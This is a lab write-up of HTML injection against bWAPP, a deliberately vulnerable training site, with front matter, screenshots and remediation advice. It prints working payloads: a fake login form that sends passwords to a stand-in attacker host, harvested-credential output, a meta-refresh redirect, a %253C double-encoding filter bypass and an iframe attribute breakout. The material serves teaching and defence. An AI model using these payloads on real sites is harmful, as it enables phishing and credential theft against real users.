---json
{
  "repo": "training",
  "slug": "bwapp-html-injection",
  "title": "No script ran, and the password still went to me",
  "summary": "Four of five bWAPP pages showed my HTML to a visitor. With JavaScript switched off, a link still became a login form on the real site, and it sent the password to my server.",
  "tags": ["web", "html-injection", "phishing", "php"],
  "facts": [
    { "label": "Platform", "value": "bWAPP by Malik Mesellem" },
    { "label": "Challenges", "value": "HTML Injection: reflected (GET, POST, URL) and stored (Blog), iFrame Injection" },
    { "label": "Weakness", "value": "CWE-79, input becomes part of the page" },
    { "label": "Tested on", "value": "Chromium 150 with JavaScript switched off, the URL page also in Firefox ESR 140" },
    { "label": "Tools", "value": "Python, two browsers, curl" }
  ],
  "clearance": "public",
  "status": "published",
  "publishedOn": "2026-12-24"
}
---
## A form that isn't theirs

![A Chromium window. The address is bwapp.localhost:5580/htmli_get.php?firstname=back! Your session has ended, and an icon in the address bar shows that JavaScript is blocked. Under the yellow header of bWAPP it says: Welcome back! Your session has ended, please sign in again. Below are the fields Login, with bee in it, and Password, with dots in it, and a Login button.](/shots/training/bwapp-fake-login.webp#1412x737 "The low level. The crossed-out sign on the right of the address means that JavaScript is off.")

This is bWAPP, a website with bugs on purpose. The address is real, the page is real, and I am signed in. Only the text and the form come from me. In Chromium's settings I switched JavaScript off, so no script can run here.

The page has one job. It asks for a name and answers "Welcome" and the name. It prints the name exactly as it arrives, so my name was a piece of a page:

```html title="My first name, with line breaks and spaces added"
back! Your session has ended, please sign in again.
<style>#main>h1, #main>p, #main>form { display: none }</style>
<div>
<form method=post action=http://evil.localhost:5590/>
<p>Login:<br><input name=login></p>
<p>Password:<br><input type=password name=password></p>
<button>Login</button>
</form>
</div>
```

The style rule hides the real form, and mine takes its place. It looks right, because it uses the style of the site. Then somebody types a password:

```console
$ python3 evil.py
The attacker's website is on http://evil.localhost:5590
somebody typed {'login': 'bee', 'password': 'm…'} on a page of http://bwapp.localhost:5580/
```

My server answers with a redirect to the real start page. The visitor was signed in the whole time, so everything looks normal again.

This is HTML injection, a close relative of XSS. My text becomes part of the page, but it needs no script.

## Five pages, four ways in

| Page | My HTML travels in | What the visitor does | What I did with it |
| --- | --- | --- | --- |
| Reflected (GET) | The address | Clicks my link | The form above |
| Reflected (POST) | The body of the request | Presses a button on my website | The same form, but see below |
| Stored (Blog) | The database | Reads the blog | Sent them to my website |
| iFrame | The address | Clicks my link | Put my website inside theirs |
| Reflected (URL) | The address | | Nothing |

The POST page needs a request from my website, and the login cookie has to travel with it. In Chromium that worked right after the login. Two minutes later the visitor ended on the login page, for the reason in my [CSRF write-up](/training/dvwa-csrf).

For the blog I wrote an entry with one more tag:

```html
Nice blog!<meta http-equiv="refresh" content="0;url=http://evil.localhost:5590/away">
```

`refresh` tells the browser to load another page, here after 0 seconds. A second user opened the list of all entries and landed on my website. They never clicked on anything of mine.

The URL page prints its own address. With curl my heading came back as real HTML. But Chromium and Firefox both write `<` as `%3C` before they send an address, so for a visitor nothing happens.

## Two filters that don't fit

```php title="functions_external.php: medium for GET and POST, medium for the iFrame, and high"
$input = str_replace("<", "&lt;", $data);
$input = str_replace(">", "&gt;", $input);
$input = urldecode($input);

return addslashes($data);

return htmlspecialchars($data, ENT_QUOTES, $encoding);
```

The first one cleans and then unpacks. I sent `%253C`. PHP makes `%3C` out of it, the filter finds no `<`, and `urldecode` turns it into one. The form was back.

At the medium level the iFrame always loads the same file, but its width still comes from the address. The second filter puts a backslash in front of every quote. That helps in PHP, but HTML doesn't know this rule. The width `250"></iframe>` ends the tag, backslash or not, and after it comes my form.

The high level is the control. `<` becomes `&lt;`, `"` becomes `&quot;`, and both happen last:

![The same address at the high level. The real page is there again, with the title HTML Injection - Reflected (GET) and its two name fields. Under them, my style rule and my form stand on the page as plain text.](/shots/training/bwapp-fake-login-high.webp#1412x737 "The same link at the high level. The browser shows my tags and doesn't obey them.")

The blog does this too, from the medium level on. The entry in the database stays the same, and on the page it is only text.

## How to fix it

- Clean a value where it is printed, for the place where it is printed, and as the last step. In PHP that is `htmlspecialchars` with `ENT_QUOTES`.
- Let nobody choose the address of an iframe freely. Pick it from a list.
- Add a second net with a header, the Content Security Policy. I put `script-src 'none'` on the answers of bWAPP, and the fake form still worked. With `form-action 'self'` the browser refused to send it, and my server heard nothing.

## What it teaches

- "Scripts are blocked" is not the end of the story. A form, a style rule and one meta tag were enough.
- The address bar tells me whose page it is. It doesn't tell me who wrote the form on it.

bWAPP has its own [website](https://www.itsecgames.com/).
